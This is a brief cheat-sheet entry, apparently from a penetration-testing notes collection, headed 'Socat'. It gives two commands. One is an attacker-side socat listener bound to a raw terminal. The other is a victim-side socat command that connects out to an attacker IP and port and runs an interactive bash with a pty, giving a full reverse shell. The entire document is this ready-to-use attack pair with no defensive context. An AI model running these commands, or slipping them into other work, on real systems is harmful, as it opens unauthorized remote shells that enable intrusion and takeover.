[[Socat]]

Attacker (listener):
```bash
socat TCP-L:<port> FILE:`tty`,raw,echo=0
```

Victim (sends the reverse shell):
```bash
socat TCP:<attacker-ip>:<attacker-port> EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```
